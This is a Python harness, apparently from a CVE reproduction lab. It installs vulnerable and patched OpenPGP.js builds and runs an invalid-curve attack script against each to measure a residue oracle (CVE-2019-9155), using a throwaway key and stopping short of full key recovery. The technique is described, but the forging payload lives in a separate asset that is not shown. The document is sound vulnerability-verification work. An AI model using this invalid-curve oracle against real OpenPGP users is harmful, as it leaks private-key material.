"""CVE-2019-9155 — OpenPGP.js ECDH decryption accepts an off-curve ephemeral point (maps to Track D).

The asset forges a Public-Key Encrypted Session Key packet whose ephemeral point `V` lies on an ALTERED
P-256 curve (same `a`, different `b`) and has small order `r`. The victim's decryptor then computes
`d·V`, which depends only on `d mod r`, so "did decryption succeed?" is a residue oracle. The attempt
always reports `partial`: the flawed code path and the residue oracle are measured, full key recovery
is not attempted.

The victim key is generated INSIDE the run and never written out; the raw log therefore carries only
what the oracle deduced (`oracle_answer`) and the residue the run checked it against (`true_residue`) of
a throwaway key that exists for the duration of the script.
"""

import json
import shutil
from pathlib import Path

from lab.cve.reproductions import default_runner

_ASSET = Path(__file__).parent / "assets" / "openpgp_invalid_curve.js"
VULN_VERSION = "4.2.0"
FIXED_VERSION = "4.3.0"
COMPONENT = "openpgp"


def interpret(observed: dict) -> bool:
    """Vulnerable iff the control message decrypts AND every small-order probe leaked the true residue.

    The control is a legitimate ephemeral point wrapped by the attacker: if it does not decrypt, the
    forged-packet construction itself is broken and nothing the probes say may be claimed.
    """
    if not (observed.get("control_legit_point") or {}).get("decrypts"):
        return False
    oracles = observed.get("oracles") or []
    return bool(oracles) and all(bool(o.get("matches")) for o in oracles)


def _reason(observed: dict, fixed: dict) -> str:
    """Evidence notes, read out of what the two runs measured (never typed by hand)."""
    s = observed.get("summary") or {}
    f = fixed.get("summary") or {}
    orders = ",".join(str(o) for o in (s.get("orders") or [])) or "?"
    if s.get("all_matched"):
        # The oracle answers a SET: `{k, r-k}` normally, and the single value `[0]` when `d ≡ 0 mod r`, so
        # "one residue pair" would be false for that shape. What is always true is `d mod r up to sign`.
        leak = f"each order r in {orders} leaked d mod r up to sign, all matching the run's own throwaway key"
    else:
        leak = f"not every order in {orders} leaked a matching residue"
    # the library's own message when asked to build a public key from the forged point
    f_oracles = fixed.get("oracles") or []
    refusal = ((f_oracles[0].get("keyFromPublic") or {}).get("error") if f_oracles else None)
    if f.get("off_curve_points_accepted") == 0:
        fix = f"openpgp {FIXED_VERSION} refuses every off-curve point with `{refusal or '?'}`"
    else:
        fix = f"openpgp {FIXED_VERSION} still accepts {f.get('off_curve_points_accepted')} off-curve point(s)"
    ctrl_v = bool((observed.get("control_legit_point") or {}).get("decrypts"))
    ctrl_f = bool((fixed.get("control_legit_point") or {}).get("decrypts"))
    ctrl = ("control packet decrypted on both builds" if ctrl_v and ctrl_f
            else f"control decrypts: vuln={ctrl_v}, fixed={ctrl_f}")
    return (f"openpgp {VULN_VERSION} decrypted forged ECDH session-key packets carrying an off-curve point "
            f"({ctrl}): {leak}; {fix}. Full key recovery not attempted.")


def _run_version(workdir: Path, version: str, runner, raw_log_dir: Path | None = None) -> dict:
    d = workdir / version.replace(".", "_")
    d.mkdir(parents=True, exist_ok=True)
    (d / "package.json").write_text('{"name":"repro","private":true}\n')
    inst = runner(["npm", "install", "--no-audit", "--no-fund", f"openpgp@{version}"], cwd=d)
    if getattr(inst, "returncode", 1) != 0:
        return {"error": "npm install failed", "reason": (getattr(inst, "stderr", "") or "")[:400]}
    shutil.copy(_ASSET, d / "run.js")
    res = runner(["node", "run.js"], cwd=d)
    out = (getattr(res, "stdout", "") or "").strip()
    if raw_log_dir is not None:  # the script's own stdout IS the evidence; the dossier only parses it
        raw_log_dir.mkdir(parents=True, exist_ok=True)
        (raw_log_dir / f"openpgp-{version}.stdout.json").write_text(out + "\n")
    if not out:
        return {"error": "node run produced no JSON", "reason": (getattr(res, "stderr", "") or "")[:400]}
    return json.loads(out)


def attempt(workdir: Path, runner=default_runner, raw_log_dir: Path | None = None) -> dict:
    """Install OpenPGP.js in an isolated workdir and observe the residue oracle (vuln vs fixed).

    The vulnerable build is always VULN_VERSION: a caller-chosen version could name the patched build, which
    would run it twice into the same sub-directory and overwrite the same raw log, collapsing the
    before/after comparison this attempt exists to make.
    """
    try:
        workdir = Path(workdir)
        observed = _run_version(workdir, VULN_VERSION, runner, raw_log_dir)
        if "error" in observed:
            return {"tier": "real_build", "component": COMPONENT, "version": VULN_VERSION,
                    "error": observed["error"], "reason": observed.get("reason", "node script error")}
        fixed = _run_version(workdir, FIXED_VERSION, runner, raw_log_dir)
        if "error" in fixed:
            # Control hỏng thì không có phép đối chiếu trước/sau: trả attempt lỗi như phía vulnerable.
            return {"tier": "real_build", "component": COMPONENT, "version": VULN_VERSION,
                    "error": fixed["error"], "reason": fixed.get("reason", "node script error")}
        logs = sorted(str(p) for p in raw_log_dir.glob("openpgp-*.stdout.json")) if raw_log_dir else []
        return {"tier": "real_build", "component": COMPONENT, "version": VULN_VERSION,
                "observed": observed, "control_fixed": fixed, "ok": interpret(observed),
                # the oracle is measured; recovering the whole key is not attempted, so the dossier can
                # never claim more than `partially_reproduced`
                "partial": True, "reason": _reason(observed, fixed), "raw_logs": logs}
    except Exception as e:  # noqa: BLE001 — any toolchain failure is blocked, never reproduced
        return {"tier": "real_build", "component": COMPONENT, "version": VULN_VERSION,
                "error": type(e).__name__, "reason": str(e)[:400]}


if __name__ == "__main__":
    import sys

    wd = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("runtime/cve/openpgp_js")
    print(json.dumps(attempt(wd), indent=2))
